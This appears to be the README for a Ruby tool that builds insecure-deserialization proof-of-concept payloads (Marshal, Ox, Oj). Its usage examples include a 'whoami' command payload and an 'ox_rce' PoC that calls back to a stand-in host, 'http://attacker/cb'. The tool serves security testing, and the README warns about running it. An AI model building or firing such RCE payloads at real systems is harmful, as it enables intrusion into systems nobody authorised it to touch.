Deserialization PoC Builder (full script PoC mode)

Overview
- This tool builds PoC payloads from PoC files under pocs/.
- Script PoCs (.rb) register builders using PocRegistry.register('name') { |payload| ... }.
- Template PoCs (.erb) are supported as well.

Safety (IMPORTANT)
- Script PoC files are executed (loaded) when the tool starts. They can run arbitrary Ruby code.
- Some PoC builders may perform destructive actions (e.g., call Ox.parse_obj, Oj.load, Marshal.load). By default destructive parsing is disabled at build time.
- To allow destructive PoC behavior at runtime, pass --exec-deserialize to the CLI. This enables $ALLOW_DESTRUCTIVE inside PoC code.
- NEVER run --exec-deserialize on untrusted input or on systems you don't control.

Usage examples
- List PoCs:
  ./bin/deser_tool.rb --list

- Build a PoC (script PoC):
  ./bin/deser_tool.rb --poc marshal_string --payload "whoami" > out.bin

- Build and base64-encode:
  ./bin/deser_tool.rb --poc ox_rce --payload "http://attacker/cb" --encode base64 > out.b64

- Enable destructive operations (DANGEROUS):
  ./bin/deser_tool.rb --poc ox_rce --payload "http://attacker/cb" --exec-deserialize

Development notes
- Add new script PoC files under pocs/ and call PocRegistry.register.
- Keep PoC files minimal and avoid running destructive or network operations during load unless you intend to.
